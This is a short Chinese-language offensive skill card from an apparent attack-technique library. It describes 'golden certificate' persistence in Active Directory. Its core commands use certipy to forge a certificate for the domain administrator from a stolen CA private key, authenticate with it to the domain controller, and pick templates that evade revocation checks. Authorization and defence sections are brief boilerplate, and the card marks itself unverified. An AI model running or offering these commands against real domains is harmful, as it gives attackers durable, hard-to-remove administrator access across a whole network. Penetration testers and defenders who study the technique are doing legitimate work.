---
title: "证书持久化"
severity: medium
product: ""
versions: ""
ports: ""
keywords: "证书持久化,next-gen,ad,golden-cert,md,证书持久化｜内网ad攻击·持久化阶段｜证书持久化,持久化阶段,——,实操命令链"
entry: "- 命令输出与预期一致（exit=0 / 返回数据结构完整）"
verified: false
sources: "HACKSEEK · next-gen/ad/golden-cert.md"
---

# 证书持久化

> 域：内网AD攻击 · 阶段：持久化 · 难度：高阶
> 定位：证书持久化（持久化阶段）—— 实操命令链

## 目标与场景
在授权内网测试中完成「证书持久化」。证书比黄金票据更难清理：CA 私钥即全域后门。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
certipy forge -ca-pfx ca.pfx -upn administrator@corp.local -subject 'CN=x' 2>/dev/null
certipy auth -pfx forged.pfx -dc-ip DC
# 吊销列表规避：禁用 CRL 检查的模板选择
```

## 验证方法
- 命令输出与预期一致（exit=0 / 返回数据结构完整）
- 把关键输出原文贴进测试记录，标注时间与来源

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：golden-cert
- 用 skill_search 检索：内网
- 用 skill_search 检索：持久化
